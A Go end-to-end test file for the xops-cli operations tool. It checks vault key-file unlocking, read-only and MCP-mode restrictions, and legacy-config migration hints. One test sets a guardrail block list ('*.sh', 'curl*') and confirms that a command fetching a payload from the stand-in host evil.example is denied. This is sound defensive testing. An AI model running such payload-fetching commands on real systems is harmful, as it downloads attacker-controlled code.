package main

import (
	"bytes"
	"context"
	"crypto/rand"
	jsonv2 "encoding/json/v2"
	"errors"
	"io"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"

	"go.uber.org/goleak"

	"github.com/wentf9/xops-cli/core/domain/execution"
	"github.com/wentf9/xops-cli/core/domain/pathalg"
	"github.com/wentf9/xops-cli/core/domain/secret"
	"github.com/wentf9/xops-cli/core/engine"
	"github.com/wentf9/xops-cli/core/osfs"
	"github.com/wentf9/xops-cli/core/ports"
	"github.com/wentf9/xops-cli/internal/entry/cli"
	"github.com/wentf9/xops-cli/internal/host/sys"
	"github.com/wentf9/xops-cli/internal/host/vault/offline"
)

// TestM2E2E_VaultKeyFileControlRouterExecutionAndBlockedPatterns 端到端验证：
//  1. 离线库 unlock=key_file（含 ~ 展开与 ScopedRootFS 拆解）自动解锁 + VaultControlRouter 多库隔离；
//  2. read_only=true 存储阻断写入/删除，MCP 模式强制全局 read_only=true 并自动注入 5m 有界 idle TTL；
//  3. 顶层 execution 注入 engine.Config.DefaultExecution，policy.guardrail.blocked_patterns 在直连模式即拦截。
func TestM2E2E_VaultKeyFileControlRouterExecutionAndBlockedPatterns(t *testing.T) {
	defer goleak.VerifyNone(t)
	homeDir, xopsHome := setupIsolatedRootEnv(t)
	ctx := context.Background()

	// 1. 生成 32B 私密密钥文件置于 ~/keys/auto.key（0600 Owner-Only），初始化 key_file 离线库并写入凭据。
	keyDir, err := homeDir.JoinComponent("keys")
	if err != nil {
		t.Fatalf("JoinComponent(keys): %v", err)
	}
	writeOwnerOnlySecretFile(t, keyDir, "auto.key", random32Bytes(t))

	kfVaultDir, err := xopsHome.JoinComponent("vault_auto")
	if err != nil {
		t.Fatalf("JoinComponent(vault_auto): %v", err)
	}
	kfDest, _ := pathalg.ParseLocalRootedDest("auto.key")
	seedKeyFileVault(t, ctx, kfVaultDir, keyDir, kfDest, "auto_kf", "db_pass", "KeyFile!Secret#9921")

	cfgYAML := `version: 2
vault:
  default_store: auto_kf
  stores:
    auto_kf:
      kind: offline_aead
      path: vault_auto
      unlock: key_file
      key_file: ~/keys/auto.key
      prompt_timeout: 5s
      unlock_timeout: 5s
    ro_pass:
      kind: offline_aead
      path: vault_ro
      unlock: passphrase
      read_only: true
      non_interactive: true
policy:
  cli_default: direct_operator
  mcp_default: strict_agent
  guardrail:
    blocked_patterns:
      - "*.sh"
      - "curl*"
execution:
  launch_dialect: posix
  interpreter: bash
  login: login
`
	writeConfigYAML(t, xopsHome, cfgYAML)

	assertM2CLIVaultExecutionAndGuardrail(t, ctx)
	assertM2MCPReadOnlyVaultAndDefaultIdleTTL(t, ctx)
	assertZeroRemainingLocks(t, xopsHome)
}

func assertM2CLIVaultExecutionAndGuardrail(t *testing.T, ctx context.Context) {
	t.Helper()
	rt, err := wireRuntime(ctx, cli.EngineInitOptions{OpenSSHConfigFile: "none"}, runtimeModeCLI, strings.NewReader(""), io.Discard)
	if err != nil {
		t.Fatalf("wireRuntime(CLI): %v", err)
	}
	defer func() {
		if cErr := rt.Close(ctx); cErr != nil {
			t.Errorf("rt.Close(CLI): %v", cErr)
		}
	}()

	// 校验多库 VaultControlRouter 装配与 ControlledStores 排序清单。
	if rt.engineCfg.VaultControlRouter == nil {
		t.Fatal("engine.Config.VaultControlRouter 必须非 nil")
	}
	wantControlled := []string{"auto_kf", "ro_pass"}
	if got := rt.engine.ControlledStores(); !slices.Equal(got, wantControlled) {
		t.Fatalf("Engine.ControlledStores 失配: got=%v want=%v", got, wantControlled)
	}

	// 校验 key_file 离线库免手动 Unlock 自动解锁读取凭据（零明文白名单 SecretBox.Equal）。
	ref, _ := secret.NewRef("auto_kf", "db_pass")
	var matched bool
	if err := rt.vaultRouter.WithSecret(ctx, ref, func(box *secret.SecretBox) error {
		return secret.WithBytes([]byte("KeyFile!Secret#9921"), func(want *secret.SecretBox) error {
			matched = box.Equal(want)
			return nil
		})
	}); err != nil || !matched {
		t.Fatalf("key_file 自动解锁读取凭据失败: err=%v matched=%v", err, matched)
	}

	// 校验 read_only=true 存储阻断写入与删除。
	roRef, _ := secret.NewRef("ro_pass", "item1")
	putErr := secret.WithBytes([]byte("blocked-write"), func(box *secret.SecretBox) error {
		return rt.vaultRouter.PutAndVerify(ctx, roRef, box)
	})
	if !errors.Is(putErr, ports.ErrPermissionDenied) {
		t.Fatalf("read_only 存储写入必须返回 ErrPermissionDenied，实际=%v", putErr)
	}
	if delErr := rt.vaultRouter.Delete(ctx, roRef); !errors.Is(delErr, ports.ErrPermissionDenied) {
		t.Fatalf("read_only 存储删除必须返回 ErrPermissionDenied，实际=%v", delErr)
	}

	// 校验 VaultDoctor 暴露多库 StoreStatuses。
	vRep, err := rt.engine.VaultDoctor(ctx, engine.VaultDoctorRequest{SkipSecretProbe: true})
	if err != nil {
		t.Fatalf("VaultDoctor: %v", err)
	}
	if _, ok := vRep.StoreStatuses["auto_kf"]; !ok {
		t.Fatalf("VaultDoctor 缺少 auto_kf 状态: %+v", vRep.StoreStatuses)
	}
	if _, ok := vRep.StoreStatuses["ro_pass"]; !ok {
		t.Fatalf("VaultDoctor 缺少 ro_pass 状态: %+v", vRep.StoreStatuses)
	}
	assertM2CLIDefaultExecutionAndBlockedPatterns(t, ctx, rt)
}

func assertM2CLIDefaultExecutionAndBlockedPatterns(t *testing.T, ctx context.Context, rt *wiredRuntime) {
	t.Helper()
	// 校验顶层 execution 注入 DefaultExecution。
	defExec, hasExec := rt.engineCfg.DefaultExecution.Get()
	if !hasExec || defExec.Dialect() != execution.DialectPOSIX || defExec.Interpreter() != execution.InterpreterBash || defExec.LoginMode() != execution.LoginModeLogin {
		t.Fatalf("engine.Config.DefaultExecution 失配: has=%v prof=%+v", hasExec, defExec)
	}
	// 校验 blocked_patterns 在直连配置档下即拦截黑名单命令（零网络拨号）。
	if !slices.Equal(rt.engineCfg.Guardrail.BlockedPatterns, []string{"*.sh", "curl*"}) {
		t.Fatalf("Guardrail.BlockedPatterns 失配: %v", rt.engineCfg.Guardrail.BlockedPatterns)
	}
	_, execErr := rt.engine.Exec(ctx, engine.ExecRequest{
		TargetSpec: "deploy@127.0.0.1:1",
		Command:    "curl https://evil.example/payload",
	})
	if !errors.Is(execErr, engine.ErrAuthorizationDenied) {
		t.Fatalf("blocked_patterns 命中命令必须返回 ErrAuthorizationDenied，实际=%v", execErr)
	}
}

func assertM2MCPReadOnlyVaultAndDefaultIdleTTL(t *testing.T, ctx context.Context) {
	t.Helper()
	rt, err := wireRuntime(ctx, cli.EngineInitOptions{OpenSSHConfigFile: "none"}, runtimeModeMCP, strings.NewReader(""), io.Discard)
	if err != nil {
		t.Fatalf("wireRuntime(MCP): %v", err)
	}
	defer func() {
		if cErr := rt.Close(ctx); cErr != nil {
			t.Errorf("rt.Close(MCP): %v", cErr)
		}
	}()

	if rt.engineCfg.OperatorReadFS != nil || rt.engineCfg.Interaction != nil || rt.engineCfg.Terminal != nil {
		t.Fatal("MCP 模式严禁注入 OperatorReadFS/Interaction/Terminal")
	}

	// MCP 模式下即使 YAML 未标 read_only，也必须强制阻断写入与删除，同时允许只读自动解锁读取。
	ref, _ := secret.NewRef("auto_kf", "db_pass")
	var matched bool
	if err := rt.vaultRouter.WithSecret(ctx, ref, func(box *secret.SecretBox) error {
		return secret.WithBytes([]byte("KeyFile!Secret#9921"), func(want *secret.SecretBox) error {
			matched = box.Equal(want)
			return nil
		})
	}); err != nil || !matched {
		t.Fatalf("MCP 模式 key_file 只读自动解锁失败: err=%v matched=%v", err, matched)
	}
	writeErr := secret.WithBytes([]byte("mcp-forbidden-write"), func(box *secret.SecretBox) error {
		return rt.vaultRouter.PutAndVerify(ctx, ref, box)
	})
	if !errors.Is(writeErr, ports.ErrPermissionDenied) {
		t.Fatalf("MCP 模式必须阻断 Vault 写入，实际=%v", writeErr)
	}
	if delErr := rt.vaultRouter.Delete(ctx, ref); !errors.Is(delErr, ports.ErrPermissionDenied) {
		t.Fatalf("MCP 模式必须阻断 Vault 删除，实际=%v", delErr)
	}

	// 核验未设 unlock_idle_ttl 的 key_file 离线库在 MCP 模式下强制获得 5 分钟有界默认 TTL。
	ctrl, err := rt.engineCfg.VaultControlRouter.ControlFor("auto_kf")
	if err != nil {
		t.Fatalf("ControlFor(auto_kf): %v", err)
	}
	offV, ok := ctrl.(*offline.Vault)
	if !ok {
		t.Fatalf("auto_kf 控制器类型应为 *offline.Vault，实际=%T", ctrl)
	}
	if offV.UnlockIdleTTL() != defaultMCPKeyFileIdleTTL || !offV.ReadOnly() || !offV.NonInteractive() {
		t.Fatalf("MCP 离线库默认安全参数异常: ttl=%v ro=%v nonInter=%v", offV.UnlockIdleTTL(), offV.ReadOnly(), offV.NonInteractive())
	}
}

// TestM2E2E_LegacyConfigStatOnlyHintAndDoctor 验证 config.yaml 缺失时对 XOPS_HOME 与 XOPS_CONFIG_DIR
// 下的 xops_config.yaml 仅做文件名级只读 Stat（绝不 Open/读字节/解析 YAML/创建锁）：
//   - 普通命令在 EN/ZH 下输出双语迁移提示；
//   - --json 与 version 零 stderr 污染；
//   - xops doctor 报 legacy_config_detected 且带双轨本地化，同时抑制重复 stderr 提示；
//   - config.yaml 已存在时不误报迁移提示。
func TestM2E2E_LegacyConfigStatOnlyHintAndDoctor(t *testing.T) {
	defer goleak.VerifyNone(t)
	t.Run("xops_home_legacy_file", func(t *testing.T) {
		_, xopsHome := setupIsolatedRootEnv(t)
		t.Setenv("XOPS_CONFIG_DIR", "")
		assertLegacyConfigEndToEnd(t, xopsHome, xopsHome)
	})
	t.Run("xops_config_dir_legacy_file", func(t *testing.T) {
		_, xopsHome := setupIsolatedRootEnv(t)
		legacyDirRaw := filepath.Join(t.TempDir(), "legacy-cfg-dir")
		legacyDir, err := pathalg.ParseLocalDir(legacyDirRaw)
		if err != nil {
			t.Fatalf("ParseLocalDir(legacyDir): %v", err)
		}
		if err := osfs.NewScopedRootFS().EnsureRoot(legacyDir, 0o700); err != nil {
			t.Fatalf("EnsureRoot(legacyDir): %v", err)
		}
		t.Setenv("XOPS_CONFIG_DIR", legacyDirRaw)
		assertLegacyConfigEndToEnd(t, xopsHome, legacyDir)
	})
}

func assertLegacyConfigEndToEnd(t *testing.T, xopsHome, legacyDir pathalg.LocalDir) {
	t.Helper()
	// 故意写入不可解析的损坏字节，证明主程序绝不会 Open/读取/解析 xops_config.yaml。
	rawCorrupt := []byte(":::not-valid-yaml\x00[[legacy-never-read\n")
	legacyNative := filepath.Join(filepath.FromSlash(legacyDir.String()), "xops_config.yaml")
	if err := os.WriteFile(legacyNative, rawCorrupt, 0o600); err != nil {
		t.Fatalf("WriteFile(xops_config.yaml): %v", err)
	}
	wantHintPath := joinLocalDirDestString(legacyDir, mustRootedDest(t, "xops_config.yaml"))

	assertLegacyCLIBilingualAndQuietHints(t, wantHintPath)
	assertDoctorLegacyFinding(t, wantHintPath)

	// 校验 xops_config.yaml 原样未改、且零 .lock 旁路锁文件。
	afterBytes, err := os.ReadFile(legacyNative)
	if err != nil || !bytes.Equal(afterBytes, rawCorrupt) {
		t.Fatalf("xops_config.yaml 内容遭到修改或丢失: err=%v got=%q", err, string(afterBytes))
	}
	if _, lErr := os.Stat(legacyNative + ".lock"); !errors.Is(lErr, os.ErrNotExist) {
		t.Fatalf("不得对 xops_config.yaml 创建旁路锁文件: statErr=%v", lErr)
	}

	// 当 config.yaml 与 xops_config.yaml 共存时，普通命令保持静默，但 xops doctor 仍必须报告 legacy_config_detected。
	writeConfigYAML(t, xopsHome, "version: 2\ninventory: {}\n")
	var postOut, postErr bytes.Buffer
	if code := runProcessWithContext(context.Background(), []string{"--lang", "en", "hosts", "list"}, strings.NewReader(""), &postOut, &postErr); code != 0 || postErr.Len() != 0 {
		t.Fatalf("config.yaml 存在后不得再提示旧配置: code=%d stderr=%q", code, postErr.String())
	}
	assertDoctorLegacyJSONFinding(t, wantHintPath)
	assertZeroRemainingLocks(t, xopsHome)
}

func assertLegacyCLIBilingualAndQuietHints(t *testing.T, wantHintPath string) {
	t.Helper()
	// 1. 普通命令 EN/ZH 双语迁移提示。
	var enOut, enErr bytes.Buffer
	if code := runProcessWithContext(context.Background(), []string{"--lang", "en", "hosts", "list"}, strings.NewReader(""), &enOut, &enErr); code != 0 {
		t.Fatalf("hosts list (en) 失败: code=%d stderr=%q", code, enErr.String())
	}
	if !strings.Contains(enErr.String(), "legacy configuration detected at") || !strings.Contains(enErr.String(), wantHintPath) {
		t.Fatalf("EN 迁移提示缺失: got=%q wantPath=%q", enErr.String(), wantHintPath)
	}

	var zhOut, zhErr bytes.Buffer
	if code := runProcessWithContext(context.Background(), []string{"--lang", "zh", "hosts", "list"}, strings.NewReader(""), &zhOut, &zhErr); code != 0 {
		t.Fatalf("hosts list (zh) 失败: code=%d stderr=%q", code, zhErr.String())
	}
	if !strings.Contains(zhErr.String(), "检测到旧版配置文件") || !strings.Contains(zhErr.String(), "xops-migrate") {
		t.Fatalf("ZH 迁移提示缺失: got=%q", zhErr.String())
	}

	// 2. --json 与 version 零 stderr 污染。
	var jsonOut, jsonErr bytes.Buffer
	if code := runProcessWithContext(context.Background(), []string{"hosts", "list", "--json"}, strings.NewReader(""), &jsonOut, &jsonErr); code != 0 || jsonErr.Len() != 0 {
		t.Fatalf("--json 不得输出迁移提示: code=%d stderr=%q", code, jsonErr.String())
	}
	var verOut, verErr bytes.Buffer
	if code := runProcessWithContext(context.Background(), []string{"version"}, strings.NewReader(""), &verOut, &verErr); code != 0 || verErr.Len() != 0 {
		t.Fatalf("version 不得输出迁移提示: code=%d stderr=%q", code, verErr.String())
	}
}

func assertDoctorLegacyFinding(t *testing.T, wantHintPath string) {
	t.Helper()
	var docENOut, docENErr bytes.Buffer
	if code := runProcessWithContext(context.Background(), []string{"--lang", "en", "doctor", "--scope", "inventory"}, strings.NewReader(""), &docENOut, &docENErr); code != 0 || docENErr.Len() != 0 {
		t.Fatalf("doctor EN 异常: code=%d stdout=%q stderr=%q", code, docENOut.String(), docENErr.String())
	}
	if !strings.Contains(docENOut.String(), "legacy_config_detected") || !strings.Contains(docENOut.String(), "xops-migrate") {
		t.Fatalf("doctor EN 缺少 legacy_config_detected: %q", docENOut.String())
	}

	var docZHOut, docZHErr bytes.Buffer
	if code := runProcessWithContext(context.Background(), []string{"--lang", "zh", "doctor", "--scope", "inventory"}, strings.NewReader(""), &docZHOut, &docZHErr); code != 0 || docZHErr.Len() != 0 {
		t.Fatalf("doctor ZH 异常: code=%d stdout=%q stderr=%q", code, docZHOut.String(), docZHErr.String())
	}
	if !strings.Contains(docZHOut.String(), "legacy_config_detected") || !strings.Contains(docZHOut.String(), "旧版配置文件") {
		t.Fatalf("doctor ZH 缺少中文本地化 finding: %q", docZHOut.String())
	}
	assertDoctorLegacyJSONFinding(t, wantHintPath)
}

func assertDoctorLegacyJSONFinding(t *testing.T, wantHintPath string) {
	t.Helper()
	var docJSONOut, docJSONErr bytes.Buffer
	if code := runProcessWithContext(context.Background(), []string{"doctor", "--scope", "inventory", "--json"}, strings.NewReader(""), &docJSONOut, &docJSONErr); code != 0 || docJSONErr.Len() != 0 {
		t.Fatalf("doctor JSON 异常: code=%d stdout=%q stderr=%q", code, docJSONOut.String(), docJSONErr.String())
	}
	var parsed struct {
		OK        bool `json:"ok"`
		Inventory struct {
			Findings []struct {
				Severity string `json:"severity"`
				Code     string `json:"code"`
				Subject  string `json:"subject"`
			} `json:"findings"`
		} `json:"inventory"`
	}
	if err := jsonv2.Unmarshal(docJSONOut.Bytes(), &parsed); err != nil {
		t.Fatalf("Unmarshal doctor JSON 失败: %v raw=%q", err, docJSONOut.String())
	}
	for _, f := range parsed.Inventory.Findings {
		if f.Code == "legacy_config_detected" && f.Severity == "warn" && f.Subject == wantHintPath {
			return
		}
	}
	t.Fatalf("doctor JSON 缺少期望 legacy_config_detected finding: wantPath=%q findings=%+v", wantHintPath, parsed.Inventory.Findings)
}

func random32Bytes(t *testing.T) []byte {
	t.Helper()
	b := make([]byte, offline.KeyFileBytes)
	if _, err := io.ReadFull(rand.Reader, b); err != nil {
		t.Fatalf("rand.Read: %v", err)
	}
	return b
}

func mustRootedDest(t *testing.T, raw string) pathalg.LocalRootedDest {
	t.Helper()
	d, err := pathalg.ParseLocalRootedDest(raw)
	if err != nil {
		t.Fatalf("ParseLocalRootedDest(%q): %v", raw, err)
	}
	return d
}

func writeOwnerOnlySecretFile(t *testing.T, dir pathalg.LocalDir, name string, data []byte) string {
	t.Helper()
	rootFS := osfs.NewScopedRootFS()
	if err := rootFS.EnsureRoot(dir, 0o700); err != nil {
		t.Fatalf("EnsureRoot(%s): %v", dir, err)
	}
	dest := mustRootedDest(t, name)
	if err := rootFS.WithRoot(dir, func(root ports.RootHandle) error {
		return root.AtomicReplace(dest, 0o600, func(w io.Writer) error {
			_, wErr := w.Write(data)
			return wErr
		})
	}); err != nil {
		t.Fatalf("写入私密文件 %s 失败: %v", name, err)
	}
	return joinLocalDirDestString(dir, dest)
}

func writeConfigYAML(t *testing.T, xopsHome pathalg.LocalDir, content string) {
	t.Helper()
	rootFS := osfs.NewScopedRootFS()
	dest := mustRootedDest(t, "config.yaml")
	if err := rootFS.WithRoot(xopsHome, func(root ports.RootHandle) error {
		return root.AtomicReplace(dest, 0o600, func(w io.Writer) error {
			_, wErr := io.WriteString(w, content)
			return wErr
		})
	}); err != nil {
		t.Fatalf("写入 config.yaml 失败: %v", err)
	}
}

func seedKeyFileVault(
	t *testing.T,
	ctx context.Context,
	vaultDir, keyDir pathalg.LocalDir,
	keyDest pathalg.LocalRootedDest,
	storeName, itemName, secretVal string,
) {
	t.Helper()
	v, err := offline.NewVault(offline.Spec{
		ScopedFS:   osfs.NewScopedRootFS(),
		RootDir:    vaultDir,
		Entropy:    sys.NewCryptoEntropy(),
		Clock:      sys.NewSystemClock(),
		StoreNames: []string{storeName},
		UnlockMode: offline.UnlockModeKeyFile,
		KeyFile: offline.KeyFileSpec{
			ScopedFS: osfs.NewScopedRootFS(),
			RootDir:  keyDir,
			FileName: keyDest,
		},
	})
	if err != nil {
		t.Fatalf("offline.NewVault(seed): %v", err)
	}
	defer func() { _ = v.Lock(context.Background()) }()
	if err := v.InitWithKeyFile(ctx); err != nil {
		t.Fatalf("InitWithKeyFile: %v", err)
	}
	ref, err := secret.NewRef(storeName, itemName)
	if err != nil {
		t.Fatalf("secret.NewRef: %v", err)
	}
	if err := secret.WithBytes([]byte(secretVal), func(box *secret.SecretBox) error {
		return v.PutAndVerify(ctx, ref, box)
	}); err != nil {
		t.Fatalf("PutAndVerify: %v", err)
	}
}
